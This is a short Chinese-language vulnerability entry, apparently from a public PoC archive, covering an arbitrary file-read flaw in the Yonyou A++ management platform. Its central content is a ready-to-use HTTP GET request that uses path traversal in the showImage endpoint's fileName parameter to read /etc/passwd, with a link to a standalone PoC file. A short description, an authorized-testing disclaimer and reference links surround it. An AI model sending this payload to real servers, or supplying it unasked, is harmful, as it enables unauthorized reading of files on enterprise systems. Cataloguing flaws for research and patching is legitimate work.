---
title: 用友A++ /ma/emp/maEmp/showImage 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 用友
product: 用友A++
published: '2026-08-14'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/cRHcm6mf-bcqjmv49SvZa--FIu9IaXKzDKsGts5OznurePl1h8aNswJ7ntFYJ8cYiXod5qxqiM9w_z-l3mTN2-aVKcxrWWnWI4YX
references:
- https://cn-sec.com/archives/2738852.html
- https://github.com/AboSteam/POPC/blob/main/%E7%94%A8%E5%8F%8BGRPA%2B%2BCloud%E6%94%BF%E5%BA%9C%E8%B4%A2%E5%8A%A1%E4%BA%91%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/138539217
---

# 用友A++ /ma/emp/maEmp/showImage 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cRHcm6mf-bcqjmv49SvZa--FIu9IaXKzDKsGts5OznurePl1h8aNswJ7ntFYJ8cYiXod5qxqiM9w_z-l3mTN2-aVKcxrWWnWI4YX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：用友A++
- **收录日期**：2026-08-14
- **PoC 状态**：Public

## 描述

用友A++（Yonyou A++）是用友网络科技股份有限公司面向大型集团企业推出的智能管理平台，提供财务、人力、供应链等核心业务模块，广泛应用于大型集团企业的数字化管理场景。用友A++ /ma/emp/maEmp/showImage 接口存在文件读取漏洞，攻击者可读取服务器任意文件。

## PoC

```http
GET /ma/emp/maEmp/showImage?fileName=/../../../../../../../../../../../etc/passwd HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友a-ma-emp-maemp-showimage-文件读取漏洞.http`](../../pocs/2026/2026_用友a-ma-emp-maemp-showimage-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/2738852.html
- https://github.com/AboSteam/POPC/blob/main/%E7%94%A8%E5%8F%8BGRPA%2B%2BCloud%E6%94%BF%E5%BA%9C%E8%B4%A2%E5%8A%A1%E4%BA%91%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/138539217
